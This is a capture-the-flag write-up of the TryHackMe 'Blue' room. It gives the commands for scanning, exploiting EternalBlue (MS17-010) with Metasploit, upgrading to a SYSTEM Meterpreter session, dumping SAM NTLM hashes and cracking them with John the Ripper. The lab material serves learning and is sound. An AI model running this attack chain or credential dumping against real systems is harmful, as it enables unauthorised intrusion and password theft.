# Tryhackme

# TryHackMe: Blue

**Date:** 29-12-2026
**Room Link:** [https://tryhackme.com/room/blue](https://tryhackme.com/room/blue)

**Category:** Exploitation Basics / Windows Exploitation (MS17-010 / EternalBlue)

---

## 🎯 Summary

Deploying and exploiting a vulnerable Windows machine leveraging the **EternalBlue (MS17-010)** SMB vulnerability, performing reconnaissance with Nmap, gaining initial access via Metasploit, escalating to a full Meterpreter session running as `NT AUTHORITY\SYSTEM`, dumping and cracking NTLM password hashes with John the Ripper, and locating all hidden flags across the system.

---

## 🔑 Key Concepts & Notes

1. **EternalBlue (MS17-010):** A critical remote code execution vulnerability in Microsoft's SMBv1 protocol that allows unauthenticated attackers to execute arbitrary code and gain system-level access.
2. **Reconnaissance:** Using Nmap scripts (`--script vuln`) to scan open ports (especially SMB on port `445`) and confirm whether a Windows target is vulnerable to `ms17-010`.
3. **Exploitation & Privilege Escalation:** Utilizing Metasploit's `ms17_010_eternalblue` module to gain an initial shell, upgrading the basic shell to a **Meterpreter** session (`shell_to_meterpreter`), verifying elevated `NT AUTHORITY\SYSTEM` privileges, and migrating into a stable system process.
4. **Credential Dumping & Cracking:** Using Meterpreter's `hashdump` command to extract local Windows SAM password hashes and cracking the non-default user's NTLM hash offline using `john` with `rockyou.txt`.

---

## 🛠️ Commands, Modules & Flags

| Tool / Command | Syntax / Example | Description (কাজের বিবরণ) |
| --- | --- | --- |
| Nmap Vuln Scan | `nmap -sV --script vuln <IP>` | Scans open ports and checks for known vulnerabilities like `ms17-010` |
| Load EternalBlue Module | `use exploit/windows/smb/ms17_010_eternalblue` | Selects the Metasploit exploit module for MS17-010 |
| Configure Target | `set RHOSTS <IP>` / `set LHOST <VPN_IP>` | Sets the target IP address and attacker listener IP |
| Upgrade Shell to Meterpreter | `use post/multi/manage/shell_to_meterpreter` | Converts a standard command shell session into an interactive Meterpreter session |
| Check Privileges & Processes | `getuid` / `ps` | Verifies current user identity (`NT AUTHORITY\SYSTEM`) and lists running processes |
| Process Migration | `migrate <PID>` | Migrates Meterpreter into a stable `SYSTEM`-level process |
| Dump Windows Hashes | `hashdump` | Extracts local user NTLM password hashes from the SAM database |
| Crack NTLM Hash | `john --format=NT --wordlist=rockyou.txt hash.txt` | Cracks extracted Windows NTLM hashes offline |

---

## 🚩 Flag / Lab Solution Notes

- **Task 1 (Recon):**
    - Scanned the target machine using `nmap -sV --script vuln <IP>`.
    - Identified open ports below 1000 and confirmed the target is running Windows and is vulnerable to **MS17-010 (EternalBlue)** on SMB port `445`.
- **Task 2 (Gain Access):**
    - Launched `msfconsole`, searched for and loaded `exploit/windows/smb/ms17_010_eternalblue`.
    - Configured `RHOSTS` and `LHOST`, set the payload (`windows/x64/shell/reverse_tcp` or `meterpreter`), and executed `exploit` to gain initial access.
- **Task 3 (Escalate):**
    - Backgrounded the initial shell (`Ctrl + Z`) and used `post/multi/manage/shell_to_meterpreter` to upgrade it to a Meterpreter session.
    - Interacted with the new session, verified `NT AUTHORITY\SYSTEM` privileges with `getuid`, listed processes (`ps`), and migrated into a stable system process using `migrate <PID>`.
- **Task 4 (Cracking):**
    - Ran `hashdump` inside Meterpreter to retrieve the local user NTLM password hashes.
    - Saved the non-default user's hash to a file and cracked it offline using John the Ripper (`john --format=NT --wordlist=rockyou.txt`).
- **Task 5 (Find Flags!):**
    - Searched the Windows filesystem (`search -f flag*.txt`) and navigated to the system root (`C:\`), Windows `System32\config` directory, and the user's `Documents` folder to capture all three flags.

---

## 💡 What I Learned

- How to detect the **MS17-010 (EternalBlue)** vulnerability on SMB (`TCP 445`) using Nmap NSE scripts.
- How to exploit a Windows target with Metasploit, upgrade a basic shell to Meterpreter, and migrate into stable `SYSTEM` processes.
- How to dump Windows SAM hashes using `hashdump` and crack NTLM hashes with John the Ripper.